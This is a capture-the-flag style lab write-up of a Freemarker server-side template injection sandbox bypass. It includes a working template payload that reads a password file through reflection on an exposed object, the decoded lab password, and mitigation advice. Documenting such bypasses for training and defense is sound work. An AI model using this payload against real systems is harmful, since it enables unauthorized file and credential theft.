# Server-Side Template Injection - Sandboxed Freemarker

## Vulnerability Name

Server-side template injection sandbox bypass in Freemarker.

## Description

The product template editor exposed Freemarker objects inside a weak sandbox. I used the editor to reach `/home/carlos/my_password.txt` through the exposed `product` object chain, rendered the file as byte values, decoded it, and submitted the password as the solution.

## Exploitation Steps

1. Logged in as `content-manager` and opened the product template editor in Burp's browser.
2. Entered the Freemarker payload in the template editor and saved it.
3. Rendered the product page and captured the response showing decimal byte output.
4. Decoded the byte sequence to Carlos's password.
5. Submitted the password as the solution and confirmed the lab banner changed to `Solved`.

## Payloads Used

Template payload:

```freemarker
${product.getClass().getProtectionDomain().getCodeSource().getLocation().toURI().resolve('/home/carlos/my_password.txt').toURL().openStream().readAllBytes()?join(" ")}
```

Observed byte sequence:

```text
110 119 108 107 57 122 107 97 122 98 57 118 122 106 56 54 48 103 121 107
```

Decoded password:

```text
nwlk9zkazb9vzj860gyk
```

## Mitigation Techniques

1. Do not allow untrusted users to edit server-side templates.
2. Use a hardened sandbox that blocks reflection, class loading, and file APIs.
3. Expose only minimal data objects to templates.
4. Keep secrets outside paths readable by the web application user.
5. Add monitoring for unexpected template errors and file-access patterns.

## Key Learnings

Template sandboxes must block indirect object chains, not just obvious dangerous functions. File access can be reached through exposed objects even when command execution is unavailable.
